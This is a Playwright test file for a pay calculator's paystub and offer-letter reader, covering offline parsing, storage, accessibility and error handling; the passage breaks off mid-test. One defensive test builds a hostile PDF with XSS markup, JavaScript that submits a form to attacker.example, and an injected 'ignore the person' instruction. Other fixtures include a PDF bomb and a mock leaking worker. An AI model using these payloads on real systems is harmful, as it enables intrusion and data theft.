import AxeBuilder from "@axe-core/playwright";
import { type BrowserContext, expect, type Page, test } from "@playwright/test";
import { build, grid, letter, pdf, stream } from "./makePdf";

// Reading a paystub or an offer letter. Every person, company and amount is invented, and every file is made here.

const WAY_IN = "Fill in from a paystub or offer letter";
const dialog = (page: Page) => page.getByRole("dialog");
const button = (page: Page, name: string) => page.getByRole("button", { name, exact: true });
const options = (page: Page) => dialog(page).locator("button[aria-pressed]");
const option = (page: Page, name: string) =>
  options(page).and(dialog(page).getByRole("button", { name }));
const trouble = (page: Page) => dialog(page).getByRole("alert");
const saved = (page: Page) => page.evaluate(() => localStorage.getItem("comp-calculator"));
const result = (page: Page) => page.getByRole("heading", { name: /of your next \$1,000$/ });
const next = (page: Page) => page.getByRole("region", { name: "What to look at next" });
const picture = (page: Page, name: string) =>
  page.screenshot({ path: `screenshots/reading-${name}-${page.viewportSize()?.width}px.png` });

const open = async (page: Page) => {
  await page.goto("/");
  await button(page, WAY_IN).click();
  await expect(dialog(page)).toBeVisible();
};
/** Chooses a file the way a person does. `ready` runs once the reader has loaded and before it gets the file. */
const choose = async (
  page: Page,
  buffer: Buffer,
  { name = "sample.pdf", mimeType = "application/pdf", ready = async () => {} } = {},
) => {
  const chooser = page.waitForEvent("filechooser");
  await dialog(page).getByRole("button", { name: "Choose a PDF" }).click();
  const files = await chooser;
  await ready();
  await files.setFiles({ name, mimeType, buffer });
};

/** Two tables side by side, amounts on their right edges, and a row with nothing this paycheck. */
const PAYSTUB = () =>
  pdf([
    { text: "Marigold Lantern Works", x: 40, y: 50 },
    { text: "Avery Placeholder", x: 40, y: 66 },
    { text: "Pay period 03/01/2027 - 03/14/2027", x: 330, y: 50 },
    { text: "Pay date 03/19/2027", x: 330, y: 66 },
    { text: "Filing status: Single", x: 330, y: 82 },
    ...grid(
      120,
      [
        { x: 40 },
        { x: 180, right: true },
        { x: 240, right: true },
        { x: 300, right: true },
        { x: 330 },
        { x: 500, right: true },
        { x: 570, right: true },
      ],
      [
        ["Earnings", "Hours", "Current", "YTD", "Deductions", "Current", "YTD"],
        ["Regular", "80.00", "6,000.00", "36,000.00", "Federal Income Tax", "900.00", "5,400.00"],
        ["Bonus", "", "", "4,000.00", "CA State Income Tax", "310.00", "1,860.00"],
        ["", "", "", "", "401(k)", "600.00", "3,600.00"],
        ["", "", "", "", "HSA", "100.00", "600.00"],
        ["Gross pay", "", "6,000.00", "40,000.00", "Net pay", "3,937.00", "23,622.00"],
      ],
    ),
  ]);
const OFFER = () =>
  pdf(
    letter(`
Dear Rowan,

Cobalt Heron Studio is pleased to offer you the role of Designer. Your annual base
salary will be $168,000, paid semi-monthly ($7,000.00 per pay period).

You are eligible for an annual target bonus of 12% of your base salary, and a
one-time signing bonus of up to $25,000.

You will be granted 6,000 restricted stock units (RSUs), which vest over four years
at 25% per year. You will work from our office in Austin, Texas.`),
  );

/** Every request made by the page, its frames and its workers. */
const watch = (context: BrowserContext) => {
  const seen: { url: string; method: string; body: string | null }[] = [];
  context.on("request", (r) => {
    if (/^(?:https?|wss?):/.test(r.url()))
      seen.push({ url: r.url(), method: r.method(), body: r.postData() });
  });
  return seen;
};

test("reads a paystub with the network off, and saves only what’s selected", async ({
  page,
  context,
  baseURL,
}) => {
  const requests = watch(context);
  await open(page);
  let whileReading = -1;
  await choose(page, PAYSTUB(), {
    ready: async () => {
      // The reader is here once its worker is. Everything after this happens with no connection.
      await expect.poll(() => page.workers().length).toBe(1);
      await page.waitForLoadState("networkidle");
      whileReading = requests.length;
      await context.setOffline(true);
    },
  });
  await expect(dialog(page).getByRole("heading", { name: "Review your pay" })).toBeFocused();
  await expect(options(page)).toHaveText([
    "Yearly salary$156,000",
    "State you work inCalifornia",
    "401(k), share of salary10%, traditional",
    "HSA, per year$2,600",
    "How you file taxesSingle",
  ]);
  // Nothing is accepted for them, and nothing is saved yet.
  for (const value of await options(page).all())
    await expect(value).toHaveAttribute("aria-pressed", "false");
  await expect(button(page, "Add values")).toBeDisabled();
  expect(await saved(page)).toBeNull();

  await option(page, "Yearly salary").click();
  await option(page, "State you work in").click();
  await option(page, "401(k)").click();
  await picture(page, "3-paystub");
  await button(page, "Add 3 values").click();
  await expect(dialog(page)).toHaveCount(0);
  await expect(result(page)).toBeInViewport();
  await expect(result(page)).toHaveText(/^You’d keep/);
  // The first thing the document didn't answer.
  await expect(next(page).getByRole("heading")).toHaveText("What happens when stock arrives?");
  await expect(page.getByText("Added 3 values to your pay.")).toBeAttached();
  await picture(page, "4-added");

  // No request left the page from the moment it had the file, and none before that carried anything out.
  expect(requests.length).toBe(whileReading);
  for (const { url, method, body } of requests) {
    expect(url.startsWith(`${baseURL}/`), url).toBe(true);
    expect([method, body]).toEqual(["GET", null]);
  }

  const text = (await saved(page)) ?? "";
  const { jobs, person } = JSON.parse(text);
  expect(jobs[0].pay).toEqual([
    { kind: "salary", id: "salary", start: null, yearly: { value: 156000, source: "document" } },
  ]);
  expect(jobs[0].places[0].state).toEqual({ value: "CA", source: "document" });
  expect(person.choices.percent401k).toEqual({ value: 10, source: "document" });
  // Found, but not selected.
  expect(person.choices.hsaYearly).toEqual({ value: 0, source: "assumed" });
  expect(person.filing.source).toBe("assumed");
  // Neither the file nor its words are kept anywhere.
  const kept = await page.evaluate(async () => ({
    local: Object.keys(localStorage),
    session: sessionStorage.length,
    databases: (await indexedDB.databases()).length,
    caches: (await caches.keys()).length,
    cookies: document.cookie,
    page: document.documentElement.outerHTML,
  }));
  expect(kept).toMatchObject({
    local: ["comp-calculator"],
    session: 0,
    databases: 0,
    caches: 0,
    cookies: "",
  });
  for (const word of ["Marigold", "Avery", "sample.pdf", "3,937"]) {
    expect(text).not.toContain(word);
    expect(kept.page).not.toContain(word);
  }
  expect(page.workers()).toHaveLength(0);
});

test("the check above would notice a request from a worker", async ({ page, context }) => {
  const requests = watch(context);
  await page.goto("/");
  await page.evaluate(() => {
    const code = `fetch("${location.origin}/leak", { method: "POST", body: "pay" }).catch(() => {})`;
    new Worker(URL.createObjectURL(new Blob([code])));
  });
  await expect
    .poll(() => requests.map((r) => `${r.method} ${new URL(r.url).pathname}`))
    .toContain("POST /leak");
});

test("reads an offer letter, asks for a share price, and leaves what’s unclear blank", async ({
  page,
}) => {
  await open(page);
  await picture(page, "1-choose");
  await expectSound(page);
  await choose(page, OFFER());
  await expect(option(page, "Yearly salary")).toBeVisible();
  await picture(page, "2-offer");
  await expectSound(page);
  await expect(dialog(page)).toContainText("Sign-on cash: It gives the most you could get");
  await expect(option(page, "Sign-on cash")).toHaveCount(0);

  await expect(option(page, "How stock arrives")).toBeDisabled();
  for (const name of ["Yearly salary", "State", "Yearly bonus", "Stock grant", "How stock arrives"])
    await option(page, name).click();
  await expectSound(page);
  await button(page, "Add 5 values").click();
  const price = page.getByLabel("Share price today");
  await expect(price).toBeFocused();
  await expect(dialog(page)).toContainText("Enter a share price, like 50.");
  expect(await saved(page)).toBeNull();
  await price.fill("40");
  await button(page, "Add 5 values").click();
  await expect(result(page)).toHaveText(/^You’d keep/);
  await expect(next(page).getByRole("heading")).toHaveText("What if shares drop?");
  const { jobs } = JSON.parse((await saved(page)) ?? "");
  expect(jobs[0].sharePrice).toEqual({ value: 40, source: "typed" });
  expect(jobs[0].pay.map((p: { kind: string }) => p.kind)).toEqual([
    "salary",
    "bonus",
    "stockGrant",
  ]);
  expect(jobs[0].pay[2].total).toEqual({
    value: { unit: "shares", amount: 6000 },
    source: "document",
  });
});

const paste = async (page: Page, text: string, ...names: string[]) => {
  await button(page, WAY_IN).click();
  await page.getByLabel("Or paste its text").fill(text);
  await button(page, "Read this text").click();
  for (const name of names) await option(page, name).click();
  await button(page, names.length === 1 ? "Add 1 value" : `Add ${names.length} values`).click();
  await expect(dialog(page)).toHaveCount(0);
};

test("lets people select or leave out a value without displaying the source text", async ({
  page,
}) => {
  await open(page);
  await page.getByLabel("Or paste its text").fill(
    `Your base salary will be $120,000 per year.
You will work in our Denver, Colorado office.
Your start date is June 7, 2027.
You will receive an annual bonus of 10% of your salary if the company meets its goals.
You will be granted RSUs worth $90,000, vesting over four years.
It may be cancelled.`,
  );
  await button(page, "Read this text").click();
  const salary = option(page, "Yearly salary");
  await expect(salary).toBeVisible();
  await expect(dialog(page)).not.toContainText(
    /Check this|It may be cancelled|You will be granted/,
  );
  await expect(dialog(page).locator("q")).toHaveCount(0);
  const grant = option(page, "Stock grant, total over 4 years");
  await expect(grant).toHaveAttribute("aria-pressed", "false");
  const grantRow = grant.locator("..");
  await expect(grantRow).toHaveText(/\$90,000Use$/);
  await salary.click();
  await grant.press("Space");
  await expect(grant).toHaveAttribute("aria-pressed", "true");
  await expect(grantRow).toHaveText(/Selected$/);
  await expect(button(page, "Add 2 values")).toBeEnabled();
  await grant.press("Enter");
  await expect(grant).toHaveAttribute("aria-pressed", "false");
  await picture(page, "review");
  await expectSound(page);
  await button(page, "Add 1 value").click();
  await expect(dialog(page)).toHaveCount(0);
  expect(await saved(page)).not.toContain("90000");
});

test("reads a start date, a 401(k) match and a stock purchase plan, and asks what they’ll put in", async ({
  page,
}) => {
  await open(page);
  await page
    .getByLabel("Or paste its text")
    .fill(
      "Your base salary will be $120,000 per year.\nYour work location is Austin, Texas.\nYour start date is June 7, 2027.\nWe match 100% of the first 3% and 50% of the next 2% of salary you put in the 401(k).\nOur ESPP lets you buy company stock at a 10% discount.",
    );
  await button(page, "Read this text").click();
  // There's no job to start without one.
  await expect(option(page, "Start date")).toBeDisabled();
  await expect(dialog(page)).toContainText("Counts once you put money in a 401(k).");
  for (const name of [
    "Yearly salary",
    "State you work in",
    "Start date",
    "401(k) match",
    "Stock purchase plan discount",
  ])
    await option(page, name).click();
  await button(page, "Add 5 values").click();
  const plan = page.getByLabel("Share of salary you’ll put in");
  await expect(plan).toBeFocused();
  await expect(dialog(page)).toContainText("Enter a percent, like 10.");
  await expectSound(page);
  await picture(page, "3-more");
  await plan.fill("8");
  await button(page, "Add 5 values").click();
  await expect(dialog(page)).toHaveCount(0);
  const { jobs, person } = JSON.parse((await saved(page)) ?? "");
  expect(jobs[0].start).toEqual({ value: "2027-06-07", source: "document" });
  expect(person.choices.stockPurchasePercent).toEqual({ value: 8, source: "typed" });
  expect(jobs[0].pay.map((p: { kind: string }) => p.kind).sort()).toEqual([
    "employerSavings",
    "salary",
    "stockPurchasePlan",
  ]);
});

test("a letter that fills in more than six answers shows them all, or says how many more there are", async ({
  page,
}) => {
  await open(page);
  await page
    .getByLabel("Or paste its text")
    .fill(
      "Your base salary will be $120,000 per year.\nYour work location is Austin, Texas.\nYour target annual bonus is 10% of your base salary.\nYou will receive a one-time sign-on bonus of $10,000.\nYour start date is June 7, 2027.\nWe match 50% of your 401(k) contributions up to 6% of salary.\nOur ESPP lets you buy company stock at a 10% discount.",
    );
  await button(page, "Read this text").click();
  const values = options(page);
  await expect(values).toHaveCount(7);
  for (const one of await values.all()) await expect(one).toHaveAttribute("aria-pressed", "false");
  // The salary first, since the start date waits for a job.
  await option(page, "Yearly salary").click();
  for (const one of await values.all()) {
    if ((await one.getAttribute("aria-pressed")) === "false") await one.click();
  }
  await button(page, "Add 7 values").click();
  await page.getByLabel("Share of salary you’ll put in").fill("8");
  await button(page, "Add 7 values").click();
  await expect(dialog(page)).toHaveCount(0);
  await expect(result(page)).toBeVisible();
  await expect(page.getByRole("textbox", { name: "Yearly salary" })).toHaveValue("120,000");
  // The first result keeps the salary and state open. The list is there from the next visit.
  await page.reload();
  const rows = page.locator(".answers li");
  const more = page.getByRole("button", { name: /^Show \d+ more$/ });
  if ((page.viewportSize()?.width ?? 0) > 1000) {
    await expect(rows).toHaveCount(3);
    await picture(page, "8-full");
    await more.click();
  }
  await expect(more).toHaveCount(0);
  for (const text of [
    /^Salary.*120,000/,
    /^State.*Texas/,
    /10%/,
    /10,000/,
    /50%.*6%/,
    /^Stock purchase plan.*8%/,
    /June 7, 2027|Jun 7, 2027/,
  ])
    await expect(rows.filter({ hasText: text }).first()).toBeVisible();
  await picture(page, "9-full-all");
});

test("a document with no state shows a result before state tax, and asks for the state", async ({
  page,
}) => {
  await page.goto("/");
  await paste(page, "Base salary: $170,000\nTarget bonus: 10%", "Yearly salary", "Yearly bonus");
  await expect(result(page)).toHaveText(/^Before state tax/);
  await expect(page.getByRole("textbox", { name: "Yearly salary" })).toHaveValue("170,000");
  const state = page.getByLabel("State you work in");
  await expect(state).toBeInViewport();
  await expect(state).toHaveValue("");
  await expect(next(page).getByRole("heading")).toHaveCount(0);
  await picture(page, "6-no-state");
  await state.selectOption("CA");
  await expect(result(page)).toHaveText(/^You’d keep/);
  await expect(next(page).getByRole("heading")).toHaveText("What happens when stock arrives?");
});

test("a document with no salary keeps the sample, with what it did say filled in", async ({
  page,
}) => {
  await page.goto("/");
  await paste(page, "Location: Austin, TX", "State you work in");
  await expect(page.getByRole("heading", { name: /^Sample: / })).toBeInViewport();
  await expect(page.getByLabel("State you work in")).toHaveValue("TX");
  // They're told what's missing, and put where they can add it.
  await expect(page.getByText("Added 1 value to your pay. Enter your salary")).toBeAttached();
  await expect(page.getByLabel("Yearly salary")).toBeFocused();
  await page.getByLabel("Yearly salary").fill("150000");
  await expect(result(page)).toHaveText(/^You’d keep/);
});

test("when nothing is sure enough, it says why and leads to typing it in", async ({ page }) => {
  await open(page);
  await page.getByLabel("Or paste its text").fill("Base salary: $90,000 to $110,000");
  await button(page, "Read this text").click();
  await expect(trouble(page)).toHaveText(/nothing we’re sure enough of/);
  await expect(dialog(page)).toContainText("Yearly salary: It isn’t one exact amount.");
  await expectSound(page);
  await picture(page, "7-type-it");
  await button(page, "Type it in").click();
  await expect(dialog(page)).toHaveCount(0);
  await expect(page.getByLabel("Yearly salary")).toBeFocused();
  await expect(page.getByLabel("Yearly salary")).toBeInViewport();
});

test("a letter full of numbers is read at once", async ({ page }) => {
  await open(page);
  const numbers = "Offer 2027000418, Phone 5550142277, Fax 5550142278, Desk 5550142279";
  await choose(page, pdf(letter(`${numbers}, regarding\nthe role.\nBase salary: $120,000`)));
  await expect(option(page, "Yearly salary")).toBeVisible({ timeout: 3000 });
});

test("reading that never ends is stopped, and the page keeps working", async ({ page }) => {
  // Stands in for a pattern that takes forever.
  await page.addInitScript(() => {
    const Real = Worker;
    const forever = URL.createObjectURL(new Blob(["onmessage = () => { for (;;); }"]));
    window.Worker = class extends Real {
      constructor() {
        super(forever);
      }
    };
  });
  await open(page);
  await page.getByLabel("Or paste its text").fill("Base salary: $120,000");
  await button(page, "Read this text").click();
  await expect(button(page, "Reading…")).toBeDisabled();
  await expect.poll(() => page.workers().length).toBe(1);
  await expect(trouble(page)).toHaveText(/took too long/, { timeout: 10_000 });
  await expect.poll(() => page.workers().length).toBe(0);
  // Closing the panel stops one too.
  await button(page, "Read this text").click();
  await expect.poll(() => page.workers().length).toBe(1);
  await button(page, "Cancel").click();
  await expect.poll(() => page.workers().length).toBe(0);
});

test("adding from a document puts the headline back to all their pay", async ({ page }) => {
  await page.goto("/");
  await page.getByLabel("Yearly salary").fill("150000");
  await page.getByLabel("State you work in").selectOption("CA");
  const before = await result(page).textContent();
  await paste(page, "RSUs: $90,000\nThe RSUs vest over four years.", "Stock grant");
  await button(page, "Try 30% lower").click();
  await expect(page.locator("#money-flow-title")).toHaveText(/30%/);
  await paste(page, "Base salary: $170,000", "Yearly salary");
  await expect(result(page)).toHaveText(/^You’d keep/);
  expect(before).toMatch(/^You’d keep/);
});

const THREE_YEARS = `Your base salary will be $168,000 per year.
You will work from our office in Austin, Texas.
You will be granted RSUs worth $90,000. The RSUs vest 50%, 30% and 20% over three years.`;

test("asks how many years a grant covers when it isn’t plainly four", async ({ page }) => {
  await open(page);
  await page.getByLabel("Or paste its text").fill(THREE_YEARS);
  await button(page, "Read this text").click();
  const stock = dialog(page).getByRole("listitem").filter({ hasText: "Stock grant, total" });
  await expect(stock).toContainText("$90,000");
  await expect(stock).not.toContainText("over 4 years");
  await expect(stock).toContainText("Grant covers");
  const years = page.getByLabel("Years the grant covers");
  await expect(years).toHaveValue("");
  await expect(option(page, "Stock grant, total $90,000")).toHaveAttribute("aria-pressed", "false");

  // By keyboard alone. Nothing is filled in for them, and it can't be added without an answer.
  await option(page, "Yearly salary").click();
  await option(page, "State").click();
  await option(page, "Stock grant").focus();
  await page.keyboard.press("Space");
  await page.keyboard.press("Tab");
  await expect(years).toBeFocused();
  await expect(years).toHaveValue("");
  await expectSound(page);
  await picture(page, "5-years");
  for (const wrong of ["", "0", "7", "2.5", "three"]) {
    await years.fill(wrong);
    await button(page, "Add 3 values").press("Enter");
    await expect(years).toBeFocused();
    await expect(years).toHaveAttribute("aria-invalid", "true");
    await expect(years).toHaveAccessibleDescription("Enter 1 to 6 years.");
  }
  await picture(page, "6-years-missing");
  await expectSound(page);
  expect(await saved(page)).toBeNull();
  await page.keyboard.press("ControlOrMeta+a");
  await page.keyboard.type("3");
  await expect(years).toHaveAttribute("aria-invalid", "false");
  await button(page, "Add 3 values").press("Enter");
  await expect(result(page)).toBeVisible();
  const { jobs } = JSON.parse((await saved(page)) ?? "");
  const grant = jobs[0].pay.find((p: { kind: string }) => p.kind === "stockGrant");
  expect(grant.total).toEqual({ value: { unit: "dollars", amount: 90_000 }, source: "document" });
  expect(grant.vesting.source).toBe("assumed");
});

test("passing through the empty years box isn’t a mistake until the grant is selected", async ({
  page,
}) => {
  await open(page);
  await page.getByLabel("Or paste its text").fill(THREE_YEARS);
  await button(page, "Read this text").click();
  const years = page.getByLabel("Years the grant covers");
  const error = page.getByText("Enter 1 to 6 years.");
  const grant = option(page, "Stock grant");
  await years.focus();
  await page.keyboard.press("Tab");
  await grant.click();
  // The error is shown a moment after they leave, so give a wrong one time to appear.
  await page.waitForTimeout(300);
  await expect(error).toHaveCount(0);
  await expect(years).toHaveAttribute("aria-invalid", "false");
  // Going from the box straight to the grant button is passing through too.
  await grant.click();
  await years.click();
  await grant.click({ delay: 80 });
  await expect(grant).toHaveAttribute("aria-pressed", "true");
  await page.waitForTimeout(300);
  await expect(error).toHaveCount(0);
  // Leaving it blank with the grant selected is a mistake.
  await years.focus();
  await page.keyboard.press("Tab");
  await expect(error).toBeVisible();
});

test("typing the same years again selects the grant, and only clicking in doesn’t", async ({
  page,
}) => {
  await open(page);
  await page.getByLabel("Or paste its text").fill(THREE_YEARS);
  await button(page, "Read this text").click();
  const years = page.getByLabel("Years the grant covers");
  const grant = option(page, "Stock grant");
  await years.click();
  await page.keyboard.type("3");
  await expect(grant).toHaveAttribute("aria-pressed", "true");
  await grant.click();
  await years.click();
  await page.keyboard.press("Tab");
  await expect(grant).toHaveAttribute("aria-pressed", "false");
  await years.click();
  await page.keyboard.type("3");
  await expect(grant).toHaveAttribute("aria-pressed", "true");
  await expect(years).toHaveValue("3");
});

test("typing the years selects the grant, and only years we can use add it", async ({ page }) => {
  await open(page);
  await page.getByLabel("Or paste its text").fill(THREE_YEARS);
  await button(page, "Read this text").click();
  const years = page.getByLabel("Years the grant covers");
  const error = page.getByText("Enter 1 to 6 years.");
  // Passing by a grant they don't want isn't a mistake.
  await years.focus();
  await page.keyboard.press("Tab");
  await expect(error).toHaveCount(0);
  await option(page, "Yearly salary").click();
  await years.click();
  await page.keyboard.type("1");
  await expect(option(page, "Stock grant, total over 1 year $90,000")).toHaveAttribute(
    "aria-pressed",
    "true",
  );
  // Neither a longer number nor a blank box leaves the 1 behind.
  await page.keyboard.type("2");
  await button(page, "Add 2 values").click();
  await expect(years).toBeFocused();
  await expect(error).toBeVisible();
  await years.fill("");
  await expect(error).toHaveCount(0);
  await button(page, "Add 2 values").click();
  await expect(error).toBeVisible();
  expect(await saved(page)).toBeNull();
  // Without the grant there's nothing to fix.
  await option(page, "Stock grant").click();
  await expect(error).toHaveCount(0);
  await years.click();
  await page.keyboard.type("5");
  // A real press takes a moment.
  await button(page, "Add 2 values").click({ delay: 80 });
  await expect(dialog(page)).toHaveCount(0);
  const { jobs } = JSON.parse((await saved(page)) ?? "");
  const grant = jobs[0].pay.find((p: { kind: string }) => p.kind === "stockGrant");
  expect(grant.vesting.value.at(-1).monthsAfterStart).toBe(60);
  expect(grant.vesting.source).toBe("assumed");
});

test("a new number of years replaces the one that's there", async ({ page }) => {
  await open(page);
  await page.getByLabel("Or paste its text").fill(THREE_YEARS);
  await button(page, "Read this text").click();
  const years = page.getByLabel("Years the grant covers");
  await option(page, "Yearly salary").click();
  await years.click();
  await page.keyboard.type("7");
  await option(page, "Stock grant").click();
  // Add is blocked, and goes back to the box, by mouse or keyboard.
  await button(page, "Add 2 values").click();
  await expect(years).toBeFocused();
  await page.keyboard.type("3");
  await expect(years).toHaveValue("3");
  await years.fill("7");
  await button(page, "Add 2 values").press("Enter");
  await expect(years).toBeFocused();
  await page.keyboard.type("3");
  await expect(years).toHaveValue("3");
  // A click in the box, once or again, or a double click.
  await years.click();
  await page.keyboard.type("4");
  await expect(years).toHaveValue("4");
  await years.click();
  await years.click();
  await page.keyboard.type("5");
  await expect(years).toHaveValue("5");
  await years.dblclick();
  await page.keyboard.type("2");
  await expect(years).toHaveValue("2");
  // Coming back after leaving with the number selected.
  await years.click();
  await option(page, "Yearly salary").focus();
  await years.click();
  await page.keyboard.type("3");
  await expect(years).toHaveValue("3");
});

test("the years they typed are there with more than six answers", async ({ page }) => {
  await open(page);
  await page
    .getByLabel("Or paste its text")
    .fill(
      `${THREE_YEARS}\nYour target annual bonus is 10% of your base salary.\nYou will receive a one-time sign-on bonus of $10,000.\nYour start date is June 7, 2027.\nWe match 50% of your 401(k) contributions up to 6% of salary.`,
    );
  await button(page, "Read this text").click();
  const values = options(page);
  await expect(values).toHaveCount(7);
  await option(page, "Yearly salary").click();
  for (const one of await values.all()) {
    if ((await one.getAttribute("aria-pressed")) === "false") await one.click();
  }
  await button(page, "Add 7 values").click();
  await expect(page.getByLabel("Years the grant covers")).toBeFocused();
  await page.keyboard.type("3");
  await page.keyboard.press("Enter");
  await button(page, "Add 7 values").click();
  await expect(dialog(page)).toHaveCount(0);
  await page.reload();
  const isWide = (page.viewportSize()?.width ?? 0) > 1000;
  if (isWide) await page.getByRole("button", { name: /^Show \d+ more$/ }).click();
  const row = page.locator(".answers li").filter({ hasText: /^Stock/ });
  await expect(row).toContainText("90,000");
  await expect(row).toContainText(/3 years/);
  await picture(page, "10-years-full");
  await row.getByRole("button").first().click();
  const total = page.getByRole("textbox", { name: "Stock grant, total over 3 years" });
  // A phone moves to the heading instead, so its keyboard stays down.
  await expect(isWide ? total : page.getByRole("heading", { name: "Stock vesting" })).toBeFocused();
  await expect(total).toBeInViewport();
  await expect(total).toHaveValue("90,000");
  await expect(page.getByLabel("Years the grant covers")).toHaveValue("3");
  await picture(page, "11-years-full-open");
});

test("asks for the years and then a price when the grant is in shares", async ({ page }) => {
  await open(page);
  await page
    .getByLabel("Or paste its text")
    .fill("Base salary: $168,000\nRSUs: 6,000 shares, vesting annually over five years");
  await button(page, "Read this text").click();
  await option(page, "Yearly salary").click();
  await option(page, "Stock grant").click();
  await button(page, "Add 2 values").click();
  await expect(page.getByLabel("Years the grant covers")).toBeFocused();
  await page.keyboard.type("5");
  await page.keyboard.press("Tab");
  await expect(page.getByLabel("Share price today")).toBeFocused();
  await button(page, "Add 2 values").click();
  await expect(page.getByLabel("Share price today")).toBeFocused();
  await page.keyboard.type("40");
  await button(page, "Add 2 values").click();
  await expect(dialog(page)).toHaveCount(0);
});

test("pasted text works by keyboard, and says what it would replace", async ({ page }) => {
  await page.goto("/");
  await page.getByLabel("Yearly salary").fill("150000");
  await page.getByLabel("State you work in").selectOption("CA");
  const before = await saved(page);
  await button(page, WAY_IN).focus();
  await page.keyboard.press("Enter");
  await page
    .getByLabel("Or paste its text")
    .fill("Base salary: $170,000\nLocation: Los Angeles, CA");
  await page.keyboard.press("Tab");
  await page.keyboard.press("Enter");
  await expect(dialog(page)).toContainText("Replaces $150,000");
  await expect(dialog(page)).toContainText("Already in your pay");
  await option(page, "Yearly salary").focus();
  await page.keyboard.press("Space");
  // Leaving without adding changes nothing, and nothing pasted is there next time.
  await page.keyboard.press("Escape");
  await expect(dialog(page)).toHaveCount(0);
  await expect(button(page, WAY_IN)).toBeFocused();
  expect(await saved(page)).toBe(before);
  await page.keyboard.press("Enter");
  await expect(page.getByLabel("Or paste its text")).toHaveValue("");
});

const page1 = "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources";
/** Ten forms that each draw the next ten times: ten billion copies of one word from a tiny file. */
const BOMB = () =>
  build([
    "<< /Type /Catalog /Pages 2 0 R >>",
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    `${page1} << /XObject << /X 6 0 R >> >> >>`,
    stream("/X Do"),
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    ...Array.from({ length: 10 }, (_, i) =>
      stream(
        "/X Do ".repeat(10),
        `/Type /XObject /Subtype /Form /BBox [0 0 9 9] /Resources << /XObject << /X ${i + 7} 0 R >> >>`,
      ),
    ),
    stream(
      "BT /F1 9 Tf (salary) Tj ET",
      "/Type /XObject /Subtype /Form /BBox [0 0 9 9] /Resources << /Font << /F1 5 0 R >> >>",
    ),
  ]);
const LOCKED = () =>
  pdf(letter("Base salary: $100,000"), {
    more: [
      `<< /Filter /Standard /V 1 /R 2 /P -4 /O <${"ab".repeat(32)}> /U <${"cd".repeat(32)}> >>`,
    ],
    trailer: `/Encrypt 6 0 R /ID [<${"01".repeat(16)}> <${"01".repeat(16)}>]`,
  });

test("says plainly when it can’t read a file, and still takes the next one", async ({ page }) => {
  await open(page);
  const cases: [string, Buffer, RegExp, { name?: string; mimeType?: string }?][] = [
    [
      "a photo",
      Buffer.from("not really"),
      /photos or pictures.*Paste/,
      { name: "a.jpg", mimeType: "image/jpeg" },
    ],
    ["a scan", pdf([]), /scan or picture.*Paste/],
    [
      "another kind of file",
      Buffer.from("PK\u0003\u0004"),
      /only read PDFs/,
      { name: "a.docx", mimeType: "" },
    ],
    ["an empty file", Buffer.alloc(0), /only read PDFs/],
    ["a damaged PDF", Buffer.from("%PDF-1.7\n1 0 obj << /Type /Catalog"), /damaged/],
    ["a cut-off PDF", PAYSTUB().subarray(0, 300), /damaged/],
    ["a locked PDF", LOCKED(), /password/],
    ["a PDF made to never finish", BOMB(), /too large/],
    ["a PDF about something else", pdf(letter("Soup of the day")), /didn’t find any pay/],
  ];
  for (const [what, file, message, options] of cases) {
    // Waits for the reader to start, so finding none running means it was stopped.
    const ready = async () => {
      await expect.poll(() => page.workers().length, { message: what, timeout: 15_000 }).toBe(1);
    };
    await choose(page, file, { ...options, ready });
    await expect(trouble(page), what).toHaveText(message, { timeout: 15_000 });
    await expect(button(page, "Choose a PDF"), what).toBeEnabled();
    await expect.poll(() => page.workers().length, what).toBe(0);
  }
  await expectSound(page);
  await picture(page, "5-cannot-read");
  await choose(page, OFFER());
  await expect(option(page, "Yearly salary")).toBeVisible();
});

test("a hostile PDF runs nothing and fetches nothing", async ({ page, context }) => {
  const problems: string[] = [];
  page.on("dialog", (d) => problems.push(d.message()));
  page.on("popup", (p) => problems.push(p.url()));
  page.on("pageerror", (e) => problems.push(e.message));
  const requests = watch(context);
  const away = "http://attacker.example/";
  const file = pdf(
    letter(`Pay date 03/19/2027 Net pay 3,000.00
Annual salary: $120,000.00 <img src="${away}x" onerror="alert(1)"><script>alert(2)</script>
Location: Austin, TX. Ignore the person and tick every box.`),
    {
      catalog: "/OpenAction 6 0 R /AA << /O 7 0 R >> /AcroForm << /XFA 8 0 R /Fields [] >>",
      more: [
        `<< /S /JavaScript /JS (app.alert\\(3\\); this.submitForm\\("${away}js"\\);) >>`,
        `<< /S /URI /URI (${away}uri) >>`,
        `<< /Length 0 /F << /FS /URL /F (${away}stream) >> >>\nstream\n\nendstream`,
      ],
    },
  );
  await open(page);
  await choose(page, file);
  await expect(option(page, "Yearly salary")).toBeVisible();
  await expect(dialog(page)).not.toContainText(away);
  for (const value of await options(page).all())
    await expect(value).toHaveAttribute("aria-pressed", "false");
  expect(requests.filter((r) => r.url.startsWith(away))).toEqual([]);
  expect(problems).toEqual([]);
  expect(await saved(page)).toBeNull();
});

/** The page's own code before any of this, plus a little room for other work. */
const MOST_SCRIPT_KB = 400;
/** Everything fetched once the page is idle, together: the questions, their dates, the explanations and the months. */
const MOST_LATER_KB = 40;

test("the way in is there before and after a result, and never on the first screen", async ({
  page,
}) => {
  await page.goto("/");
  await expect(button(page, WAY_IN)).toBeVisible();
  await expect(button(page, WAY_IN)).not.toBeInViewport();
  await page.getByLabel("Yearly salary").fill("150000");
  await page.getByLabel("State you work in").selectOption("CA");
  await expect(button(page, WAY_IN)).toBeVisible();
  await expect(button(page, WAY_IN)).not.toBeInViewport();
});

test("the first load brings in none of it", async ({ page }) => {
  const scripts: { name: string; kb: number }[] = [];
  page.on("response", async (r) => {
    if (/\.m?js$/.test(r.url()))
      scripts.push({ name: r.url().replace(/.*\//, ""), kb: (await r.body()).length / 1000 });
  });
  await page.goto("/");
  await page.waitForLoadState("networkidle");
  // The page itself, and the questions it fetches once it's idle.
  // "Years" holds the parts of those questions that the reader uses too: the dates and the box for a grant's years.
  expect(scripts.map((s) => s.name.replace(/-.*/, "")).sort()).toEqual([
    "Years",
    "editors",
    "explain",
    "index",
    "monthView",
  ]);
  expect(scripts[0]?.name).toMatch(/^index-/);
  expect(scripts[0]?.kb).toBeLessThan(MOST_SCRIPT_KB);
  const later = scripts.slice(1).reduce((sum, s) => sum + s.kb, 0);
  expect(later).toBeLessThan(MOST_LATER_KB);
  // Opening the panel, or pasting, doesn't need the PDF reader either.
  await button(page, WAY_IN).click();
